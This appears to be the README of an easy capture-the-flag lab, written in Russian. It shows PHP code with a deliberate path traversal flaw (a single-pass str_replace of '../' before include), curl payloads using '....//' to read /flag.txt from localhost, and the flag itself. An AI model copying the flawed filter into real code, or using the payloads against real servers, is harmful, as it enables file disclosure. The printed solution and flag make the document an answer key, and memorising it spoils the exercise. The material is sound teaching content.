# Название Библиотека «Знание» — LFI, double path traversal (лёгкая)

Приготовьте сырники на завтрак, пообедайте борщем. Рецепты все есть. 
Есть секретный рецепт спрятанный от глаз.

## Запуск

```bash
docker build -t lfi-library .
docker run -p 8080:80 lfi-library
# http://localhost:8080
```

или

```bash
docker compose up --build
```

## Задание

Прочитать файл `/flag.txt` через параметр `?page=`.

## Уязвимость

```php
$page = str_replace("../", "", $page);
$file = __DIR__ . '/pages/' . $page;
include $file;
```

`str_replace` вырезает `../` **один раз**, поэтому `....//` после замены
превращается в `../`.

## Решение (writeup)

1. Обычный traversal не работает — фильтр вырезает `../`, остаётся
   `flag.txt`, а такого файла в `pages/` нет:

```bash
curl -s 'http://localhost:8080/?page=../../../../flag.txt'
```

2. Обходим фильтр «двойным» обходом:

```bash
curl -s 'http://localhost:8080/?page=....//....//....//....//flag.txt'
```

3. Что происходит на сервере:

```text
"....//....//....//....//flag.txt"
  → str_replace("../", "")  →  "../../../../flag.txt"
  → include(__DIR__ . '/pages/../../../../flag.txt')  →  /flag.txt
```

4. В ответе — HTML-страница с флагом. Если нужно только значение:

```bash
curl -s 'http://localhost:8080/?page=....//....//....//....//flag.txt' \
  | grep -o 'RCPISS{[^}]*}'
```

> Число уровней (`....//` × 4) нужно, чтобы подняться из `/var/www/html/pages/`
> до корня `/`.

## Флаг

`RCPISS{d0ubl3_tr4v3rs4l}`